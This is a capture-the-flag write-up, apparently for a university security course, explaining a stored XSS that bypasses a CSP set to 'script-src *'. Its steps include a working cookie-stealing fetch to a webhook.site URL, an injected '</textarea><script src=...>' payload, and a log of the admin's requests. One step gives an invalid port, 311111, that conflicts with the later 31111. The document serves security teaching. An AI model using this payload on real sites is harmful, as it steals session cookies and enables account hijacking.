# Challenge `Read my lips: No more scripts!` writeup

- **Vulnerability:** What type of vulnerability is being exploited
    Stored Cross-Site Scripting (XSS) with misconfigured Content Security Policy (CSP)
  
- **Where:** Where is the vulnerability present
    On the `Content` field of Add a new blogpost for review, combined with a weak CSP configuration specifically with `script src`
  
- **Impact:** What results of exploiting this vulnerability
    Allows execution of arbitrary JavaScript from external sources in the admin's browser context. This violates **confidentiality** by exfiltrating the admin's session cookies, including the `SECRET` flag, and could lead to potentially **integrity** and **availability** problems through session hijacking.

- **NOTE:** Any other observation
    While the application implements Content Security Policy (CSP) to block inline scripts, the policy is misconfigured with `script-src *`, which allows loading scripts from ANY external domain. This defeats the purpose of CSP protection. The attack still uses the same `</textarea>` breakout technique from previous challange but loads the malicious JavaScript from an external server instead of embedding it inline.

## Steps to reproduce

1. SSH into nexus server:
   ```bash
   ssh <your_ist_user>@nexus.rnl.tecnico.ulisboa.pt
   ```
   In my case <your_ist_user> = ist1104145

2. Create a malicious JavaScript file `read_my_lips_no_more_scripts.js`:
   ```bash
   echo "fetch('https://webhook.site/157b162b-c2d4-4849-a699-172956953fdb/?c='+document.cookie);" > read_my_lips_no_more_scripts.js
   ```
   The idea is whoever runs this script I will get their cookies

3. Start an HTTP server on nexus (use a port between 30000-40000):
   ```bash
   python3 -m http.server 311111
   ```

4. Navigate to the blog application's main page

5. In the "Add a new blogpost for review" section, create a new blog post with:
   - **Title**: Any text
   - **Content**: 
   ```html
   </textarea><script src="http://193.136.164.129:31111/read_my_lips_no_more_scripts.js"></script>
   ```

6. Click `Create Post` to submit the blog post

7. Click `Update post and send it for admin review` to trigger the admin review process

8. Wait approximately 5 seconds for the automated admin review

9. Monitor the nexus terminal - you should see a GET request
    ```
    Serving HTTP on 0.0.0.0 port 31111 (http://0.0.0.0:31111/) ...
    94.126.149.198 - - [06/Dec/2025 13:46:26] "GET /read_my_lips_no_more_scripts.js HTTP/1.1" 200 -
    193.136.164.149 - - [06/Dec/2025 13:46:30] "GET /read_my_lips_no_more_scripts.js HTTP/1.1" 200 -
    ```

10. Check your webhook.site URL

11. The admin's cookies, including the `SECRET` flag, should have been captured in the webhook request

[(POC)](read_my_lips_no_more_scripts.js)